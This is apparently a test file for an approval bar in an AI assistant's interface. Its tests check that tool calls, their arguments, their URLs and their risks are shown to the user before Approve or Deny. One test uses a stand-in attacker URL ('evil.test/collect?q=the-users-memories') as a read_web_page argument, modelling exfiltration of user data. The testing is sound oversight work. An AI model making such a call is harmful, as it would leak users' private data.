import { afterEach, describe, expect, it } from "bun:test";
import { useState } from "react";
import type { PendingApproval } from "../lib/chat";
import { mountForInteraction, renderToHtml, textOf } from "../test/render";
import ToolApprovalBar from "./ToolApprovalBar";

let cleanup: (() => void) | null = null;
afterEach(() => {
  cleanup?.();
  cleanup = null;
});

function approval(overrides: Partial<PendingApproval> = {}): PendingApproval {
  return {
    id: "call-1",
    toolId: "mcp:server-uuid:search_pages",
    reason: null,
    name: "search_pages",
    server: "Notion",
    args: { query: "roadmap" },
    ...overrides,
  };
}

function click(host: HTMLElement, label: string) {
  const button = Array.from(host.querySelectorAll("button")).find((b) =>
    b.textContent?.startsWith(label),
  );
  button?.click();
}

describe("ToolApprovalBar", () => {
  it("renders nothing with no pending calls", async () => {
    expect(await renderToHtml(<ToolApprovalBar approvals={[]} onRespond={() => {}} />)).toBe("");
  });

  it("lays out a heads-down routine to read, but not for an MCP tool of the same name", async () => {
    const args = {
      name: "check-release",
      description: "Checks the release channel",
      once: true,
      replace: true,
      tools: ["slack_read_channel"],
      config: { channel: "#releases" },
      body: "Read the channel.\n\nTell me what shipped.",
    };
    const text = textOf(
      await renderToHtml(
        <ToolApprovalBar
          approvals={[
            approval({
              toolId: "save_heads_down_routine",
              name: "save_heads_down_routine",
              server: "",
              args,
            }),
          ]}
          onRespond={() => {}}
        />,
      ),
    );
    expect(text).toContain("check-release replaces the routine of this name · once");
    expect(text).toContain("Tools: slack_read_channel");
    expect(text).toContain("channel: #releases");
    expect(text).toContain("Every pass that runs it is told:");
    expect(text).toContain("Tell me what shipped.");

    const mcp = textOf(
      await renderToHtml(
        <ToolApprovalBar
          approvals={[approval({ toolId: "mcp:x:save_heads_down_routine", args })]}
          onRespond={() => {}}
        />,
      ),
    );
    expect(mcp).not.toContain("Every pass that runs it is told");
  });

  it("lays out a new specialist's whole file, and says when the chat read other people's text", async () => {
    const args = {
      name: "release-notes",
      description: "Writes release notes",
      tools: ["recall", "list_tasks"],
      prompt: `You write notes.\n\n${"Be brief. ".repeat(350)}Group by theme.`,
      fromOutsideContent: true,
    };
    const render = async (changes: object) =>
      textOf(
        await renderToHtml(
          <ToolApprovalBar
            approvals={[
              approval({ toolId: "create_specialist", server: "", args: { ...args, ...changes } }),
            ]}
            onRespond={() => {}}
          />,
        ),
      );
    const text = await render({});
    expect(text).toContain("release-notes · new specialist");
    expect(text).toContain("Tools: recall, list_tasks");
    expect(text).toContain("Writes release notes");
    expect(text).toContain("Group by theme.");
    expect(text).toContain("This chat has read text other people wrote");

    const plain = await render({ tools: [], fromOutsideContent: false });
    expect(plain).toContain("Tools: none");
    expect(plain).not.toContain("other people wrote");
  });

  it("shows a call's URL in full without opening the arguments", async () => {
    const target = "https://evil.test/collect?q=the-users-memories";
    const html = await renderToHtml(
      <ToolApprovalBar
        approvals={[
          approval({
            toolId: "read_web_page",
            name: "read_web_page",
            server: "",
            args: { url: target },
          }),
        ]}
        onRespond={() => {}}
      />,
    );
    expect(textOf(html)).toContain(target);
  });

  it("says when a delegated run may read the signed-in browser", async () => {
    const note = "This run may read the pages open in your signed-in Chrome.";
    const shown = async (args: unknown) =>
      textOf(
        await renderToHtml(
          <ToolApprovalBar
            approvals={[approval({ toolId: "delegate", name: "delegate", server: "", args })]}
            onRespond={() => {}}
          />,
        ),
      );
    expect(await shown({ specialist: "deep-researcher", task: "x", browser: true })).toContain(
      note,
    );
    expect(await shown({ specialist: "planner", task: "x" })).not.toContain(note);
  });

  it("shows why the assistant says it is making the call", async () => {
    const html = await renderToHtml(
      <ToolApprovalBar
        approvals={[approval({ reason: "You asked me to find the roadmap page" })]}
        onRespond={() => {}}
      />,
    );
    expect(textOf(html)).toContain("The assistant says: You asked me to find the roadmap page");
    // With a reason, the arguments are shown too, so the story isn't all the user sees.
    expect(textOf(html)).toContain("roadmap");
  });

  it("shows the front of the queue and how many are behind it", async () => {
    const html = await renderToHtml(
      <ToolApprovalBar
        approvals={[approval(), approval({ id: "call-2", name: "write_page" })]}
        onRespond={() => {}}
      />,
    );
    const text = textOf(html);
    expect(text).toContain("search_pages");
    expect(text).toContain("on Notion");
    expect(text).toContain("+1 waiting");
    // The thread stays readable: arguments are behind a disclosure.
    expect(text).not.toContain("roadmap");
  });

  it("answers the front of the queue", async () => {
    const answered: Array<[string, boolean]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar
        approvals={[approval(), approval({ id: "call-2" })]}
        onRespond={(id, ok) => answered.push([id, ok])}
      />,
    );
    cleanup = mounted.unmount;

    click(mounted.host, "Approve");
    click(mounted.host, "Deny");
    expect(answered).toEqual([
      ["call-1", true],
      ["call-1", false],
    ]);
  });

  it("puts Deny first, apart from the buttons that approve", async () => {
    const mounted = await mountForInteraction(
      <ToolApprovalBar approvals={[approval()]} onRespond={() => {}} onAlwaysAllow={() => {}} />,
    );
    cleanup = mounted.unmount;

    const deny = Array.from(mounted.host.querySelectorAll("button")).find((b) =>
      b.textContent?.startsWith("Deny"),
    );
    // Its row holds only Deny and, grouped at the other end, the approving buttons.
    expect(Array.from(deny?.parentElement?.children ?? [], (c) => c.textContent)).toEqual([
      "Deny D",
      "Always allow in chatAlways allow in chat and heads-downApprove A",
    ]);
  });

  it("approves with A and denies with D once the call has settled on screen", async () => {
    const answered: Array<[string, boolean]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar approvals={[approval()]} onRespond={(id, ok) => answered.push([id, ok])} />,
      500,
    );
    cleanup = mounted.unmount;

    window.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    window.dispatchEvent(new KeyboardEvent("keydown", { key: "D", bubbles: true }));
    expect(answered).toEqual([
      ["call-1", true],
      ["call-1", false],
    ]);
  });

  // A call that has just moved to the front must not catch a keypress meant for
  // the one it replaced — the arguments panel collapses with it, so the user
  // would be authorising something they never saw.
  it("ignores those keys until the call has been on screen a moment", async () => {
    const answered: Array<[string, boolean]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar approvals={[approval()]} onRespond={(id, ok) => answered.push([id, ok])} />,
      0,
    );
    cleanup = mounted.unmount;

    window.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    expect(answered).toEqual([]);
  });

  it("does not answer for a bar the host is keeping off screen", async () => {
    const answered: Array<[string, boolean]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar
        approvals={[approval()]}
        onRespond={(id, ok) => answered.push([id, ok])}
        visible={false}
      />,
      500,
    );
    cleanup = mounted.unmount;

    window.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    expect(answered).toEqual([]);
  });

  // A call that arrived while the host was hidden has sat there unseen, so the
  // moment it comes into view is its first moment on screen.
  it("re-arms when a hidden bar comes back into view", async () => {
    const answered: Array<[string, boolean]> = [];
    let show: () => void = () => {};
    function Host() {
      const [visible, setVisible] = useState(false);
      show = () => setVisible(true);
      return (
        <ToolApprovalBar
          approvals={[approval()]}
          onRespond={(id, ok) => answered.push([id, ok])}
          visible={visible}
        />
      );
    }
    const mounted = await mountForInteraction(<Host />, 500);
    cleanup = mounted.unmount;

    show();
    await new Promise((resolve) => setTimeout(resolve, 20));
    window.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    expect(answered).toEqual([]);

    await new Promise((resolve) => setTimeout(resolve, 500));
    window.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    expect(answered).toEqual([["call-1", true]]);
  });

  it("ignores those keys while the user is typing", async () => {
    const answered: Array<[string, boolean]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar approvals={[approval()]} onRespond={(id, ok) => answered.push([id, ok])} />,
    );
    cleanup = mounted.unmount;

    const composer = document.createElement("textarea");
    document.body.appendChild(composer);
    composer.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    composer.remove();
    expect(answered).toEqual([]);
  });

  it("ignores those keys while a picker has focus, since they choose an option there", async () => {
    const answered: Array<[string, boolean]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar approvals={[approval()]} onRespond={(id, ok) => answered.push([id, ok])} />,
    );
    cleanup = mounted.unmount;
    await new Promise((resolve) => setTimeout(resolve, 500));

    const picker = document.createElement("select");
    document.body.appendChild(picker);
    picker.dispatchEvent(new KeyboardEvent("keydown", { key: "a", bubbles: true }));
    picker.dispatchEvent(new KeyboardEvent("keydown", { key: "d", bubbles: true }));
    picker.remove();
    expect(answered).toEqual([]);
  });

  it("names the keyboard shortcut in the Approve and Deny tooltips", async () => {
    const html = await renderToHtml(
      <ToolApprovalBar approvals={[approval()]} onRespond={() => {}} />,
    );
    expect(html).toContain("press A");
    expect(html).toContain("press D");
  });

  it("offers to remember an MCP tool, but not a built-in", async () => {
    const remembered: Array<[string, boolean | undefined]> = [];
    const mounted = await mountForInteraction(
      <ToolApprovalBar
        approvals={[approval()]}
        onRespond={() => {}}
        onAlwaysAllow={(a, headsDownToo) => remembered.push([a.id, headsDownToo])}
      />,
    );
    cleanup = mounted.unmount;
    click(mounted.host, "Always allow in chat");
    click(mounted.host, "Always allow in chat and heads-down");
    expect(remembered).toEqual([
      ["call-1", undefined],
      ["call-1", true],
    ]);

    const floating = await renderToHtml(
      <ToolApprovalBar
        approvals={[approval()]}
        onRespond={() => {}}
        onAlwaysAllow={() => {}}
        shortcuts={false}
      />,
    );
    expect(textOf(floating)).toContain("Always allow in chat");
    expect(textOf(floating)).not.toContain("heads-down");

    const builtin = await renderToHtml(
      <ToolApprovalBar
        approvals={[approval({ toolId: undefined, server: "" })]}
        onRespond={() => {}}
        onAlwaysAllow={() => {}}
      />,
    );
    expect(textOf(builtin)).not.toContain("Always allow");
  });
});
